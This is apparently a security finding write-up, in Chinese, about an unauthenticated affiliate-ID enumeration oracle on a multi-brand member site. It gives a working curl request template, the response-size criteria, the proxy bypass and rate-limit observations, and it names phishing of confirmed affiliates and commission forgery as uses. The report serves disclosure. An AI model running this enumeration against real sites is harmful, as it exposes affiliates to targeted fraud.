# MemberSite /api/Site/AffiliateCheck 三档联盟 ID 存在性 oracle（零凭据）

## 一句话
`POST /api/Site/AffiliateCheck` 零凭据、零 Cookie、无边缘挑战门，body 仅 `{"affCode":"<值>"}`，
按 **151B / errorCode 0（存在）** vs **180B / errorCode 1145（不存在）** vs **192B / errorCode 1144（格式不合法）**
三档稳定二分，可无限速枚举全站联盟代理 ID。

## 前置条件
- 目标为 MemberSite 系多品牌会员/联盟站（Next.js 前端 + `membersite-bf-b1.api` 内网后端，`x-site-id` 分发）
- 零账号 / 零 Cookie / 零 Token / 零 Authorization
- **必须直连**：平台录制代理不可用时改裸 TCP CONNECT 隧道（本实例 mihomo `127.0.0.1:17890`），
  或 `curl -sk --noproxy '*'`。走被改写的代理会得到全阴性假结论
- `Content-Type: application/json` **且 body 非空**，否则返回 `rawMessage: "A non-empty request body is required."`
- 建议带 `x-site-id: <站点号>`（本实例 101；未验证是否必需）

## 请求模板

```bash
H='https://www.<brand>.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
CB="cb=$(date +%s%N)"

curl -sk --noproxy '*' -A "$UA" \
  -H 'Content-Type: application/json' -H 'x-site-id: 101' \
  -X POST "$H/api/Site/AffiliateCheck?$CB" \
  -d '{"affCode":"12345"}' -w '\n[%{http_code} %{size_download}]\n'
```

## 三档判据

| 档 | body 长度 | errorCode | message | 含义 |
|----|-----------|-----------|---------|------|
| 存在 | 151B | `0` | `""`（`data:0`） | 该 affCode 是有效联盟代理 ID |
| 不存在 | 180B | `1145` | `Affiliate ID cant be found` | 格式合法但无此代理 |
| 格式不合法 | 192B | `1144` | `Affiliate ID allows 5-20 numeric only.` | 先收敛枚举空间（5–20 位纯数字） |

真实回显（2026-11-12）：

```
POST /api/Site/AffiliateCheck  {"affCode":"12345"}
→ 200 {"data":0,"errorCodePrefix":"me","errorCode":0,"message":"","rawErrorCode":"","rawMessage":"","args":null}
  同批命中：12341 12342 12345 12347 12348 12351 11110 11111 11112 11115 11116（12345 / 11111 各连打 3 轮稳定）

{"affCode":"12346"} → 200 / 180B {"data":0,"errorCode":1145,"message":"Affiliate ID cant be found"}

{"affCode":"admin"} → 200 / 192B {"errorCode":1144,"message":"Affiliate ID allows 5-20 numeric only."}
```

## 关键旁证（缺一就可能误判）

1. **参数真实性**：`{"affCode":false}` → `errorCode:1` + `The JSON value could not be converted to System.String. Path: $.affCode`
   ⇒ affCode 被强类型绑定，非静默忽略。
2. **DTO 全名泄露**：`body=[]` → `The JSON value could not be converted to MemberSite.Model.AffiliateExitsReq. Path: $`
   ⇒ 坐实这是「联盟存在性检查」端点。
3. **穿透中间件**：响应头恒带 `x-middleware-rewrite: http://membersite-bf-b1.api/api/Site/AffiliateCheck?cb=...`
   ⇒ 请求确实穿到内网后端，不是边缘伪造 200。
4. **无认证门**：全程无 Cookie/token；响应无 `x-auth-error`、无 `errorCode 114`
   （对比同站 `/api/AccountStrict/GetCustProfile` 基线 = 401 / 196B / errorCode 114 / `x-auth-error: true`）。
5. **参数名来源**：前端 bundle 明文
   `affiliateCheck:G.query({query:G=>{let{affCode:U}=G;return{url:"Site/AffiliateCheck",method:"POST",data:{affCode:U}}}})`
   —— 不要猜参数名。

## 速率实测
26 个值、间隔 3s、单次连打约 1 分钟：**无 429、无验证码升级、无 IP 封禁**。

## 影响与边界（如实）
- 泄露面仅为「某整数是否为有效联盟代理 ID」这一布尔量；`data` 恒 0，响应不含代理用户名/金额/联系方式。
- 上游价值：把凭据强度验证空间先收敛到 5–20 位纯数字；可对已确认存在的代理做定向社工/钓鱼、
  佣金归属伪造、注册时 `affCode` 绑定校验的下游验证。
- 单条响应不构成跨主体业务数据读取，故定 **low**。未做任何写操作。

## 常见失败原因
1. 走了会改写响应的代理 → 三档全同形或全 200；换裸 TCP / `--noproxy '*'`
2. body 为空或没带 `Content-Type: application/json` → `A non-empty request body is required.`，看起来像端点不存在
3. 用 GET 打 → 405/404（这是 POST-only 端点）
4. 拿到 `errorCode 114` + `x-auth-error: true` → 打错端点了（那是会员资料类接口），不是本条
5. 所有值都回 1144 → 格式门在前面，先把候选改成 5–20 位纯数字